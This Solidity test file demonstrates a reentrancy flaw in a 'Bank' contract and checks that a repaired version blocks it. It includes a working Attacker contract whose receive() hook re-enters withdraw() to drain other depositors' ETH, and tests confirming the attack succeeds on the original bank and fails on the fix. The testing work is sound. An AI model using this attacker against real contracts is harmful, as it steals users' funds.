// SPDX-License-Identifier: Apache-2.0
pragma solidity 0.8.35;

import {Bank} from "contracts/bank/Bank.sol";
import {Bank as BankRepaired} from "contracts/bank/BankRepaired.sol";
import {expectReason} from "test/Reason.sol";

contract Attacker {
    Bank private immutable bank;

    constructor(Bank target) {
        bank = target;
    }

    function run() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    /// The bank pays before it clears the balance, so every payment can ask for the next one.
    receive() external payable {
        if (address(bank).balance >= msg.value) bank.withdraw();
    }
}

contract Saver {
    function save(BankRepaired bank) external payable {
        bank.deposit{value: msg.value}();
    }

    function leave(BankRepaired bank) external {
        bank.withdraw();
    }

    receive() external payable {}
}

contract BankTest {
    /// The attack. It reverts when the attacker does not get what the attack is after.
    function attack(Bank target) external {
        // Other people save 10 ETH.
        target.deposit{value: 10 ether}();

        // The attacker puts in 1 ETH and withdraws again and again, before the bank clears the balance.
        Attacker attacker = new Attacker(target);
        attacker.run{value: 1 ether}();

        require(address(attacker).balance == 11 ether, "the attacker did not get 11 ETH");
        require(address(target).balance == 0, "the bank still has money");
    }

    function test_attack_works_on_bank() external {
        this.attack(new Bank());
    }

    /// The same steps against the repaired version. The reason is compared too, so a test that breaks by accident does not count.
    function test_same_attack_fails_on_repaired_bank() external {
        try this.attack(Bank(address(new BankRepaired()))) {
            revert("the attack still works");
        } catch Error(string memory reason) {
            expectReason(reason, "payment failed");
        }
    }

    function test_repaired_bank_still_works() external {
        BankRepaired bank = new BankRepaired();
        Saver saver = new Saver();
        saver.save{value: 1 ether}(bank);
        bank.deposit{value: 2 ether}();

        saver.leave(bank);
        require(address(saver).balance == 1 ether, "the saver did not get the deposit back");
        require(address(bank).balance == 2 ether, "the money of the others is gone");
    }
}
